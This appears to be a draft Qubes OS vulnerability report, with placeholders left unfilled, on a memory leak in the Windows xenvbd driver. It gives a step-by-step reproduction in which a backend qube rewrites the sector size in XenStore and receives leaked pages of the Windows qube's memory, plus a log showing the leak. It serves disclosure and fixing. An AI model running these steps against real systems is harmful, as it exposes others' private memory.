### Qubes OS release

R4.3.2, `qubes-windows-tools-4.3.0-1` (xenvbd version <version>)

### Brief summary

A compromised qube that provides a block device to a Windows qube can read memory of that Windows qube by raising the sector size of the disk in XenStore while it is attached. This needs Qubes Windows Tools and a block device attached from that qube, for example a USB drive from sys-usb, so no default setup is affected. On R4.3.2 with Windows 11, one 4 KiB write arrived in the other qube followed by seven pages of other memory of the Windows qube.

### Steps to reproduce

1. Create a Windows 11 qube `win11` and install Qubes Windows Tools 4.3.0-1 in it.
2. In an AppVM `storage`, run `truncate -s 128M disk.img`.
3. In `storage`, run `sudo losetup -f --show disk.img`. It prints `/dev/loop0`.
4. In dom0, run `qvm-block attach win11 storage:loop0`.
5. In `win11`, write 512 bytes to the new disk, raw and unbuffered.
6. In dom0, run `xl domid win11`.
7. In `storage`, run `sudo xenstore-write backend/vbd/<that number>/51840/sector-size 4096`.
8. In `win11`, write 4096 bytes at offset 1 MiB of the disk, raw and unbuffered.
9. In `storage`, read `disk.img` at offsets 1 MiB and 8 MiB.

The proof folder linked below has programs for steps 5, 8 and 9, and one script that runs all steps from dom0.

### Expected behavior

`disk.img` holds only the bytes written in steps 5 and 8, at the offsets they were written to.

### Actual behavior

`disk.img` is empty at 1 MiB. At 8 MiB it holds the 4096 bytes and then seven more pages from the memory of `win11`. One of them is a page of a buffer that another process was writing to its system disk.

```
REGION W1PAGE-unshifted(lba512=2048) off=0x100000 len=4096 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-shifted-x8(lba512=2048) off=0x800000 len=32768 nonzero=24591 trigger_bytes=4096 other_nonzero=20495 victim_secret_hits=64
  page+0x01000 nonzero=4096 trigger_bytes=0 other_nonzero=4096 victim_secret_hits=64
```

### Additional information

Workaround: don't attach block devices from less trusted qubes to Windows qubes. Without an attached device the other qube has no backend entry to change.

Limits: the other qube can't choose which pages it gets, and no run showed memory of the Windows qube being overwritten. Disks that dom0 provides are not a way in.

Affected: Qubes Windows Tools 4.3.0-1, which builds xenvbd from commit `db1af4dede92`. Upstream master `df4cd2c55715` has the same code.

Upstream report: UPSTREAM_ARCHIVE_URL. `SUPPORT.md` of Xen says that the Windows frontends trust the backend, so I reported it there as a normal bug. Qubes takes PV driver updates from upstream.

Logs, scripts and a tested reference change: PROOF_URL

<details><summary>Observed trace (driver as shipped, sector size changed from 512 to 4096)</summary>

```
@@TRACE@@
```

</details>

Models used: finding by Gemini 4 Carbon and Gemini 4 Neon, verification by Claude Opus 5.5 and Gemini 4 Neon, reference fix and text by Claude Fable 5.2, tests by Claude Fable 5.2, Claude Opus 5.5 and GPT 6.3 Astra, review by @@CRITICS@@.
Written with AI assistance.
